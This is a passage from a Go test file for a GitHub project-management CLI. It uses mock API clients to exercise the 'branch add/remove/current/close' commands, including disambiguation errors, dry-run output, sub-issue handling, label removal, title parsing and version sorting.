		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.issueByNumber = &api.Issue{ID: "ISSUE_42", Number: 42, Title: "Fix login bug", State: "OPEN"}
	mock.projectItemID = "ITEM_42"

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	if err := runBranchAddWithDeps(cmd, &branchAddOptions{issueNumber: 42}, cfg, mock); err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	if len(mock.addSubIssueCalls) != 1 {
		t.Fatalf("Expected 1 AddSubIssue call, got %d", len(mock.addSubIssueCalls))
	}
	call := mock.addSubIssueCalls[0]
	if call.parentIssueID != "TRACKER_123" || call.childIssueID != "ISSUE_42" {
		t.Errorf("Expected AddSubIssue(TRACKER_123, ISSUE_42), got (%s, %s)", call.parentIssueID, call.childIssueID)
	}
}

// AC2: branch add errors with a disambiguation list when multiple branches are active.
func TestRunBranchAddWithDeps_MultipleActiveBranches_ReturnsDisambiguation(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "T1", Number: 100, Title: "Branch: release/v1.0.0", State: "OPEN"},
		{ID: "T2", Number: 101, Title: "Branch: patch/v1.0.1", State: "OPEN"},
	}
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	err := runBranchAddWithDeps(cmd, &branchAddOptions{issueNumber: 42}, cfg, mock)
	if err == nil {
		t.Fatal("Expected error for multiple active branches, got nil")
	}
	expected := "multiple active branches. Specify one: release/v1.0.0, patch/v1.0.1"
	if err.Error() != expected {
		t.Errorf("Expected '%s', got: %s", expected, err.Error())
	}
	// Must not silently pick one and mutate.
	if len(mock.setFieldCalls) != 0 || len(mock.addSubIssueCalls) != 0 {
		t.Errorf("Expected no mutations on ambiguous add, got setField=%d addSubIssue=%d",
			len(mock.setFieldCalls), len(mock.addSubIssueCalls))
	}
}

// AC1: branch remove unlinks the sub-issue relationship established by branch add.
func TestRunBranchRemoveWithDeps_UnlinksSubIssue(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.issueByNumber = &api.Issue{ID: "ISSUE_42", Number: 42, Title: "Fix login bug", State: "OPEN"}
	mock.projectItemID = "ITEM_42"
	mock.projectItemFieldValue = "v1.2.0" // currently assigned

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	if err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 42}, cfg, mock); err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	if len(mock.removeSubIssueCalls) != 1 {
		t.Fatalf("Expected 1 RemoveSubIssue call, got %d", len(mock.removeSubIssueCalls))
	}
	call := mock.removeSubIssueCalls[0]
	if call.parentIssueID != "TRACKER_123" || call.childIssueID != "ISSUE_42" {
		t.Errorf("Expected RemoveSubIssue(TRACKER_123, ISSUE_42), got (%s, %s)", call.parentIssueID, call.childIssueID)
	}
}

// AC2: branch remove errors with a disambiguation list when multiple branches are active.
func TestRunBranchRemoveWithDeps_MultipleActiveBranches_ReturnsDisambiguation(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "T1", Number: 100, Title: "Branch: release/v1.0.0", State: "OPEN"},
		{ID: "T2", Number: 101, Title: "Branch: patch/v1.0.1", State: "OPEN"},
	}
	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	err := runBranchRemoveWithDeps(cmd, &branchRemoveOptions{issueNumber: 42}, cfg, mock)
	if err == nil {
		t.Fatal("Expected error for multiple active branches, got nil")
	}
	expected := "multiple active branches. Specify one: release/v1.0.0, patch/v1.0.1"
	if err.Error() != expected {
		t.Errorf("Expected '%s', got: %s", expected, err.Error())
	}
}

// AC3: branch current errors with a disambiguation list when the fast-path label
// query returns multiple active branch trackers.
func TestRunBranchCurrentWithDeps_MultipleActiveBranches_ReturnsDisambiguation(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssuesByLabels = []api.Issue{
		{ID: "T1", Number: 100, Title: "Branch: release/v1.0.0", State: "OPEN"},
		{ID: "T2", Number: 101, Title: "Branch: patch/v1.0.1", State: "OPEN"},
	}
	cfg := testBranchConfig()
	cmd, _ := newTestBranchCmd()

	err := runBranchCurrentWithDeps(cmd, &branchCurrentOptions{}, cfg, mock)
	if err == nil {
		t.Fatal("Expected error for multiple active branches, got nil")
	}
	expected := "multiple active branches. Specify one: release/v1.0.0, patch/v1.0.1"
	if err.Error() != expected {
		t.Errorf("Expected '%s', got: %s", expected, err.Error())
	}
}

// AC3: branch current fast path ignores non-tracker issues that happen to carry
// the active+branch labels, falling back to the title scan.
func TestRunBranchCurrentWithDeps_FastPathFiltersNonTrackers(t *testing.T) {
	mock := setupMockForBranch()
	// Fast-path label query returns an issue that is NOT a branch tracker.
	mock.openIssuesByLabels = []api.Issue{
		{ID: "X", Number: 500, Title: "Some mislabeled issue", State: "OPEN"},
	}
	// Fallback title scan finds the real tracker.
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN", SubIssueCount: 3},
	}
	cfg := testBranchConfig()
	cmd, buf := newTestBranchCmd()

	if err := runBranchCurrentWithDeps(cmd, &branchCurrentOptions{}, cfg, mock); err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}
	if !strings.Contains(buf.String(), "v1.2.0") {
		t.Errorf("Expected fallback to find 'v1.2.0', got: %s", buf.String())
	}
}

// AC4: round trip — an issue added via branch add is enumerated (and handled) by
// branch close, rather than orphaned with a stale Branch field.
func TestRunBranchAddThenClose_RoundTrip(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.issueByNumber = &api.Issue{ID: "ISSUE_42", Number: 42, Title: "Fix login bug", State: "OPEN"}
	mock.projectItemID = "ITEM_42"

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	// ACT 1: add #42 to the branch.
	addCmd, _ := newTestBranchCmd()
	if err := runBranchAddWithDeps(addCmd, &branchAddOptions{issueNumber: 42}, cfg, mock); err != nil {
		t.Fatalf("branch add failed: %v", err)
	}
	if len(mock.addSubIssueCalls) != 1 {
		t.Fatalf("Expected branch add to link #42 as a sub-issue, got %d links", len(mock.addSubIssueCalls))
	}

	// ARRANGE 2: GitHub now returns #42 as an (incomplete) sub-issue of the tracker.
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_42", Number: 42, Title: "Fix login bug", State: "OPEN",
			Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.setFieldCalls = nil // observe only close's field writes

	// ACT 2: close the branch.
	closeCmd, _ := newTestBranchCmd()
	if err := runBranchCloseWithDeps(closeCmd, &branchCloseOptions{branchName: "v1.2.0", yes: true}, cfg, mock); err != nil {
		t.Fatalf("branch close failed: %v", err)
	}

	// ASSERT: close handled #42 — Branch cleared and status moved to backlog.
	var clearedBranch, movedBacklog bool
	for _, c := range mock.setFieldCalls {
		if c.fieldID == "Branch" && c.value == "" {
			clearedBranch = true
		}
		if c.fieldID == "Status" && c.value == "Backlog" {
			movedBacklog = true
		}
	}
	if !clearedBranch {
		t.Errorf("Expected close to clear Branch field for #42; setFieldCalls=%+v", mock.setFieldCalls)
	}
	if !movedBacklog {
		t.Errorf("Expected close to move #42 to Backlog; setFieldCalls=%+v", mock.setFieldCalls)
	}
}

func TestResolveCurrentBranch_NoActiveReleases(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{} // No active releases
	cfg := testBranchConfig()

	// ACT
	_, err := resolveCurrentBranch(cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatal("Expected error when no active releases, got nil")
	}
	if err.Error() != "no active branch found" {
		t.Errorf("Expected 'no active branch found' error, got: %s", err.Error())
	}
}

func TestResolveCurrentBranch_OneActiveRelease(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{Title: "Branch: patch/0.9.7"},
	}
	cfg := testBranchConfig()

	// ACT
	releaseName, err := resolveCurrentBranch(cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Unexpected error: %v", err)
	}
	if releaseName != "patch/0.9.7" {
		t.Errorf("Expected 'patch/0.9.7', got '%s'", releaseName)
	}
}

func TestResolveCurrentBranch_MultipleActiveReleases(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{Title: "Branch: release/v1.0.0"},
		{Title: "Branch: patch/v1.0.1"},
	}
	cfg := testBranchConfig()

	// ACT
	_, err := resolveCurrentBranch(cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatal("Expected error when multiple active branches, got nil")
	}
	expectedMsg := "multiple active branches. Specify one: release/v1.0.0, patch/v1.0.1"
	if err.Error() != expectedMsg {
		t.Errorf("Expected '%s' error, got: %s", expectedMsg, err.Error())
	}
}

func TestBranchCloseCommand_AcceptsOptionalArgument(t *testing.T) {
	cmd := NewRootCommand()
	closeCmd, _, err := cmd.Find([]string{"branch", "close"})
	if err != nil {
		t.Fatalf("branch close command not found: %v", err)
	}

	// Should accept 0 arguments
	if err := closeCmd.Args(closeCmd, []string{}); err != nil {
		t.Errorf("Expected no error with 0 arguments, got: %v", err)
	}

	// Should accept 1 argument
	if err := closeCmd.Args(closeCmd, []string{"release/v1.0.0"}); err != nil {
		t.Errorf("Expected no error with 1 argument, got: %v", err)
	}

	// Should reject 2 arguments
	if err := closeCmd.Args(closeCmd, []string{"release/v1.0.0", "extra"}); err == nil {
		t.Error("Expected error with 2 arguments, got nil")
	}
}

func TestBranchCloseCommand_UseDescription(t *testing.T) {
	cmd := NewRootCommand()
	closeCmd, _, err := cmd.Find([]string{"branch", "close"})
	if err != nil {
		t.Fatalf("branch close command not found: %v", err)
	}

	// Should show optional argument in usage
	if closeCmd.Use != "close [branch-name]" {
		t.Errorf("Expected Use 'close [branch-name]', got '%s'", closeCmd.Use)
	}
}

func TestRunBranchCloseWithDeps_DryRun_ShowsPreview(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", dryRun: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error in dry-run mode, got: %v", err)
	}

	// Should not close tracker issue in dry-run
	if len(mock.closeIssueCalls) != 0 {
		t.Errorf("Expected 0 CloseIssue calls in dry-run, got %d", len(mock.closeIssueCalls))
	}

	// Should show preview
	output := buf.String()
	if !strings.Contains(output, "[DRY RUN]") {
		t.Error("Expected output to contain '[DRY RUN]'")
	}
	if !strings.Contains(output, "Would close branch: v1.2.0") {
		t.Error("Expected output to contain 'Would close branch: v1.2.0'")
	}
	if !strings.Contains(output, "Would close tracker issue #100") {
		t.Error("Expected output to contain 'Would close tracker issue #100'")
	}
}

func TestBranchCloseCommand_HasDryRunFlag(t *testing.T) {
	cmd := NewRootCommand()
	closeCmd, _, err := cmd.Find([]string{"branch", "close"})
	if err != nil {
		t.Fatalf("branch close command not found: %v", err)
	}

	flag := closeCmd.Flags().Lookup("dry-run")
	if flag == nil {
		t.Fatal("Expected --dry-run flag to exist")
	}

	// Verify it's a boolean flag
	if flag.Value.Type() != "bool" {
		t.Errorf("Expected --dry-run to be bool, got %s", flag.Value.Type())
	}
}

func TestParseBranchTitle(t *testing.T) {
	tests := []struct {
		name        string
		title       string
		wantVersion string
		wantTrack   string
	}{
		{
			name:        "simple version with Branch prefix",
			title:       "Branch: v1.2.0",
			wantVersion: "1.2.0",
			wantTrack:   "stable",
		},
		{
			name:        "simple version with Release prefix",
			title:       "Release: v1.2.0",
			wantVersion: "1.2.0",
			wantTrack:   "stable",
		},
		{
			name:        "version with codename",
			title:       "Release: v1.2.0 (Phoenix)",
			wantVersion: "1.2.0",
			wantTrack:   "stable",
		},
		{
			name:        "patch track",
			title:       "Branch: patch/1.1.1",
			wantVersion: "1.1.1",
			wantTrack:   "patch",
		},
		{
			name:        "beta track",
			title:       "Release: beta/2.0.0",
			wantVersion: "2.0.0",
			wantTrack:   "beta",
		},
		{
			name:        "patch track with v prefix",
			title:       "Branch: patch/v1.1.1",
			wantVersion: "1.1.1",
			wantTrack:   "patch",
		},
		{
			name:        "release track with codename",
			title:       "Branch: release/v2.0.0 (Aurora)",
			wantVersion: "2.0.0",
			wantTrack:   "release",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			gotVersion, gotTrack := parseBranchTitle(tt.title)
			if gotVersion != tt.wantVersion {
				t.Errorf("parseBranchTitle(%q) version = %q, want %q", tt.title, gotVersion, tt.wantVersion)
			}
			if gotTrack != tt.wantTrack {
				t.Errorf("parseBranchTitle(%q) track = %q, want %q", tt.title, gotTrack, tt.wantTrack)
			}
		})
	}
}

// #1088: a stray space before the codename must not reach the Branch value.
func TestExtractBranchVersion_TrimsSurroundingSpace(t *testing.T) {
	got := extractBranchVersion("Branch: release/v1.0.0  (Phoenix)")
	if got != "release/v1.0.0" {
		t.Errorf("extractBranchVersion() = %q, want %q", got, "release/v1.0.0")
	}
}

// =============================================================================
// Benchmark Tests for Branch Current Optimization
// =============================================================================

// generateBenchmarkProjectItems creates N project items for benchmarking.
// Half are assigned to the target release, half to other releases.
func generateBenchmarkProjectItems(n int, targetRelease string) []api.ProjectItem {
	items := make([]api.ProjectItem, n)
	for i := 0; i < n; i++ {
		release := targetRelease
		if i%2 == 0 {
			release = "other-release"
		}
		items[i] = api.ProjectItem{
			ID: fmt.Sprintf("ITEM_%d", i),
			Issue: &api.Issue{
				ID:     fmt.Sprintf("ISSUE_%d", i),
				Number: i + 1,
				Title:  fmt.Sprintf("Issue %d", i+1),
				State:  "OPEN",
			},
			FieldValues: []api.FieldValue{
				{Field: "Release", Value: release},
				{Field: "Status", Value: "In progress"},
			},
		}
	}
	return items
}

// BenchmarkBranchCurrent_ActiveLabel benchmarks the fast path (active+branch label lookup)
func BenchmarkBranchCurrent_ActiveLabel(b *testing.B) {
	mock := &mockBranchClient{
		openIssuesByLabels: []api.Issue{
			{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN", SubIssueCount: 50},
		},
		project: &api.Project{
			ID:     "PROJECT_1",
			Number: 1,
			Title:  "Test Project",
		},
	}

	cfg := testBranchConfig()
	cmd, _ := newTestBranchCmd()
	opts := &branchCurrentOptions{}

	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		mock.getOpenIssuesByLabelsCalls = nil
		_ = runBranchCurrentWithDeps(cmd, opts, cfg, mock)
	}
}

// BenchmarkBranchCurrent_Fallback benchmarks the fallback path (title scan)
func BenchmarkBranchCurrent_Fallback(b *testing.B) {
	mock := &mockBranchClient{
		openIssuesByLabels: nil, // No active label match
		openIssues: []api.Issue{
			{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN", SubIssueCount: 50},
		},
		project: &api.Project{
			ID:     "PROJECT_1",
			Number: 1,
			Title:  "Test Project",
		},
	}

	cfg := testBranchConfig()
	cmd, _ := newTestBranchCmd()
	opts := &branchCurrentOptions{}

	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		mock.getOpenIssuesByLabelsCalls = nil
		_ = runBranchCurrentWithDeps(cmd, opts, cfg, mock)
	}
}

// BenchmarkBranchClose_Optimized benchmarks the branch close command
// with repository-scoped filtering.
func BenchmarkBranchClose_Optimized(b *testing.B) {
	itemCount := 100
	mock := &mockBranchClient{
		openIssues: []api.Issue{
			{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
		},
		project: &api.Project{
			ID:     "PROJECT_1",
			Number: 1,
			Title:  "Test Project",
		},
		projectItems: generateBenchmarkProjectItems(itemCount, "v1.2.0"),
	}

	cfg := testBranchConfig()

	// Create temp dir for config (required by branch close)
	tempDir := b.TempDir()
	configPath := tempDir + "/.gh-pmu.json"
	_ = cfg.Save(filepath.Dir(configPath))
	originalDir, _ := os.Getwd()
	_ = os.Chdir(tempDir)
	defer func() { _ = os.Chdir(originalDir) }()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		mock.getProjectItemsCalls = nil
		mock.closeIssueCalls = nil
		_ = runBranchCloseWithDeps(cmd, opts, cfg, mock)
	}

	b.ReportMetric(float64(itemCount), "items_processed")
}

// =============================================================================
// Assigned Label Tests
// =============================================================================

func TestBranchRemoveWithDeps_RemovesAssignedLabel(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	mock.issueByNumber = &api.Issue{
		ID:         "ISSUE_42",
		Number:     42,
		Title:      "Test Issue",
		State:      "OPEN",
		Repository: api.Repository{Owner: "testowner", Name: "testrepo"},
	}
	mock.project = &api.Project{ID: "proj-1", Number: 1}
	mock.projectItemID = "ITEM_42"
	mock.projectItemFieldValue = "v1.2.0"

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchRemoveOptions{issueNumber: 42}

	err := runBranchRemoveWithDeps(cmd, opts, cfg, mock)
	if err != nil {
		t.Fatalf("Unexpected error: %v", err)
	}

	// Verify RemoveLabelFromIssue was called with 'assigned'
	if len(mock.removeLabelCalls) != 1 {
		t.Fatalf("Expected 1 RemoveLabelFromIssue call, got %d", len(mock.removeLabelCalls))
	}
	call := mock.removeLabelCalls[0]
	if call.labelName != "assigned" {
		t.Errorf("Expected label 'assigned', got %q", call.labelName)
	}
	if call.issueID != "ISSUE_42" {
		t.Errorf("Expected issueID 'ISSUE_42', got %q", call.issueID)
	}
}

func TestBranchRemoveWithDeps_SkipsLabelRemovalForClosedIssue(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	mock.issueByNumber = &api.Issue{
		ID:         "ISSUE_42",
		Number:     42,
		Title:      "Closed Issue",
		State:      "CLOSED",
		Repository: api.Repository{Owner: "testowner", Name: "testrepo"},
	}
	mock.project = &api.Project{ID: "proj-1", Number: 1}
	mock.projectItemID = "ITEM_42"
	mock.projectItemFieldValue = "v1.2.0"

	cfg := testBranchConfig()
	cfg.Fields["branch"] = config.Field{Field: "Branch"}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchRemoveOptions{issueNumber: 42}

	err := runBranchRemoveWithDeps(cmd, opts, cfg, mock)
	if err != nil {
		t.Fatalf("Unexpected error: %v", err)
	}

	// Verify RemoveLabelFromIssue was NOT called for closed issue
	if len(mock.removeLabelCalls) != 0 {
		t.Errorf("Expected 0 RemoveLabelFromIssue calls for closed issue, got %d", len(mock.removeLabelCalls))
	}
}

func TestBranchCloseWithDeps_RemovesAssignedLabelFromOpenIssues(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// 2 open sub-issues + 1 closed sub-issue
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Open issue 1", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
		{ID: "ISSUE_2", Number: 42, Title: "Open issue 2", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
		{ID: "ISSUE_3", Number: 43, Title: "Done issue", State: "CLOSED", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.projectItemIDs = map[string]string{
		"ISSUE_1": "ITEM_1",
		"ISSUE_2": "ITEM_2",
	}
	mock.projectItemFieldValues = map[string]string{
		"ITEM_1": "In Progress",
		"ITEM_2": "Ready",
	}

	cfg := testBranchConfig()
	cfg.Fields["status"] = config.Field{
		Field: "Status",
		Values: map[string]string{
			"backlog": "Backlog",
		},
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)
	if err != nil {
		t.Fatalf("Unexpected error: %v", err)
	}

	// Verify RemoveLabelFromIssue was called for 2 open issues, not the closed one
	if len(mock.removeLabelCalls) != 2 {
		t.Fatalf("Expected 2 RemoveLabelFromIssue calls for open issues, got %d", len(mock.removeLabelCalls))
	}
	for _, call := range mock.removeLabelCalls {
		if call.labelName != "assigned" {
			t.Errorf("Expected label 'assigned', got %q", call.labelName)
		}
		if call.issueID == "ISSUE_3" {
			t.Error("Should NOT remove label from closed issue ISSUE_3")
		}
	}
}

func TestBranchCloseWithDeps_LabelErrorIsNonBlocking(t *testing.T) {
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{
			ID:     "TRACKER_123",
			Number: 100,
			Title:  "Branch: v1.2.0",
			State:  "OPEN",
		},
	}
	// Sub-issue — open, will trigger label removal
	mock.subIssues = []api.SubIssue{
		{ID: "ISSUE_1", Number: 41, Title: "Open issue", State: "OPEN", Repository: api.Repository{Owner: "testowner", Name: "testrepo"}},
	}
	mock.projectItemIDs = map[string]string{
		"ISSUE_1": "ITEM_1",
	}
	mock.projectItemFieldValues = map[string]string{
		"ITEM_1": "In Progress",
	}
	mock.removeLabelErr = errors.New("label API error")

	cfg := testBranchConfig()
	cfg.Fields["status"] = config.Field{
		Field: "Status",
		Values: map[string]string{
			"backlog": "Backlog",
		},
	}
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// Non-blocking: the close still completes when label removal fails, but the
	// failure is reported as a partial success rather than a clean exit (#938).
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)
	if len(mock.closeIssueCalls) != 1 {
		t.Fatalf("Label error should be non-blocking: the tracker must still be closed")
	}
	if !api.IsPartialSuccess(err) || !strings.Contains(err.Error(), "#41") {
		t.Fatalf("expected a partial-success error naming #41's label removal, got: %v", err)
	}
}

func TestRunBranchCloseWithDeps_UsesSubIssuesInsteadOfProjectScan(t *testing.T) {
	// ARRANGE: Set up tracker with sub-issues (not project items)
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.subIssues = []api.SubIssue{
		{
			ID:         "ISSUE_A",
			Number:     10,
			Title:      "Feature A",
			State:      "CLOSED",
			Repository: api.Repository{Owner: "testowner", Name: "testrepo"},
		},
		{
			ID:         "ISSUE_B",
			Number:     11,
			Title:      "Feature B",
			State:      "CLOSED",
			Repository: api.Repository{Owner: "testowner", Name: "testrepo"},
		},
	}

	// With no branch field on the board, there is nothing to search by.
	mock.projectFields = []api.ProjectField{{Name: "Status"}}

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify GetSubIssues was called with tracker number
	if len(mock.getSubIssuesCalls) != 1 {
		t.Fatalf("Expected 1 GetSubIssues call, got %d", len(mock.getSubIssuesCalls))
	}
	if mock.getSubIssuesCalls[0].number != 100 {
		t.Errorf("Expected GetSubIssues for tracker #100, got #%d", mock.getSubIssuesCalls[0].number)
	}

	// Verify GetProjectItemsMinimal was NOT called
	if len(mock.getProjectItemsMinimalCalls) != 0 {
		t.Errorf("Expected 0 GetProjectItemsMinimal calls, got %d", len(mock.getProjectItemsMinimalCalls))
	}

	// Verify output shows correct issue count
	output := buf.String()
	if !strings.Contains(output, "2 done") {
		t.Errorf("Expected output to mention '2 done', got: %s", output)
	}

	// Verify tracker was closed
	if len(mock.closeIssueCalls) != 1 {
		t.Fatalf("Expected 1 CloseIssue call, got %d", len(mock.closeIssueCalls))
	}
}

func TestRunBranchCloseWithDeps_SubIssues_IncompleteMovedToBacklog(t *testing.T) {
	// ARRANGE: Tracker with mix of done and open sub-issues
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.subIssues = []api.SubIssue{
		{
			ID:         "ISSUE_A",
			Number:     10,
			Title:      "Done Feature",
			State:      "CLOSED",
			Repository: api.Repository{Owner: "testowner", Name: "testrepo"},
		},
		{
			ID:         "ISSUE_B",
			Number:     11,
			Title:      "Incomplete Feature",
			State:      "OPEN",
			Repository: api.Repository{Owner: "testowner", Name: "testrepo"},
		},
	}
	mock.projectItemIDs = map[string]string{
		"ISSUE_B": "ITEM_B",
	}

	// With no branch field on the board, there is nothing to search by.
	mock.projectFields = []api.ProjectField{{Name: "Status"}}

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, buf := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err != nil {
		t.Fatalf("Expected no error, got: %v", err)
	}

	// Verify output shows 1 done, 1 incomplete
	output := buf.String()
	if !strings.Contains(output, "1 done") {
		t.Errorf("Expected '1 done' in output, got: %s", output)
	}
	if !strings.Contains(output, "1 incomplete") {
		t.Errorf("Expected '1 incomplete' in output, got: %s", output)
	}

	// Verify GetProject was called (needed for field operations on incomplete issues)
	// but GetProjectItemsMinimal was NOT called
	if len(mock.getProjectItemsMinimalCalls) != 0 {
		t.Errorf("Expected 0 GetProjectItemsMinimal calls, got %d", len(mock.getProjectItemsMinimalCalls))
	}

	// Verify backlog move: SetProjectItemField should be called for status
	foundBacklogSet := false
	for _, call := range mock.setFieldCalls {
		if call.value == "Backlog" {
			foundBacklogSet = true
		}
	}
	if !foundBacklogSet {
		t.Error("Expected incomplete issue to be moved to backlog")
	}
}

func TestRunBranchCloseWithDeps_GetSubIssuesError(t *testing.T) {
	// ARRANGE
	mock := setupMockForBranch()
	mock.openIssues = []api.Issue{
		{ID: "TRACKER_123", Number: 100, Title: "Branch: v1.2.0", State: "OPEN"},
	}
	mock.getSubIssuesErr = errors.New("failed to get sub-issues")

	cfg := testBranchConfig()
	cleanup := setupBranchTestDir(t, cfg)
	defer cleanup()

	cmd, _ := newTestBranchCmd()
	opts := &branchCloseOptions{branchName: "v1.2.0", yes: true}

	// ACT
	err := runBranchCloseWithDeps(cmd, opts, cfg, mock)

	// ASSERT
	if err == nil {
		t.Fatal("Expected error, got nil")
	}
	if !strings.Contains(err.Error(), "failed to get sub-issues") {
		t.Errorf("Expected error about sub-issues, got: %v", err)
	}
}

// ============================================================================
// sortBranchesByVersionDesc Tests
// ============================================================================

func TestSortBranchesByVersionDesc_SortedOrder(t *testing.T) {
	releases := []branchInfo{
		{version: "1.0.0"},
		{version: "3.0.0"},
		{version: "2.0.0"},
		{version: "1.5.0"},
	}
	sortBranchesByVersionDesc(releases)
	expected := []string{"3.0.0", "2.0.0", "1.5.0", "1.0.0"}
	for i, r := range releases {
		if r.version != expected[i] {
			t.Errorf("index %d: got %s, want %s", i, r.version, expected[i])
		}
	}
}

// TestCompareVersions_ReleasePrefixOrdersHigherAbove verifies that a version
// behind a "release/" prefix is compared on its version segment (#970).
func TestCompareVersions_ReleasePrefixOrdersHigherAbove(t *testing.T) {
	if got := compareVersions("release/v2.0.0", "release/v1.0.0"); got <= 0 {
		t.Errorf("compareVersions(%q, %q) = %d, want > 0", "release/v2.0.0", "release/v1.0.0", got)
	}
}

// TestSortBranchesByVersionDesc_PrefixedVersions verifies descending order for
// tracker versions that carry a "release/" prefix (#970).
func TestSortBranchesByVersionDesc_PrefixedVersions(t *testing.T) {
	releases := []branchInfo{
		{version: "release/v1.0.0"},
		{version: "release/v3.0.0"},
		{version: "release/v2.0.0"},
		{version: "release/v1.5.0"},
	}
	sortBranchesByVersionDesc(releases)
	expected := []string{"release/v3.0.0", "release/v2.0.0", "release/v1.5.0", "release/v1.0.0"}
	for i, r := range releases {
		if r.version != expected[i] {
			t.Errorf("index %d: got %s, want %s", i, r.version, expected[i])
		}
	}
}

func TestSortBranchesByVersionDesc_EqualVersions(t *testing.T) {
	releases := []branchInfo{
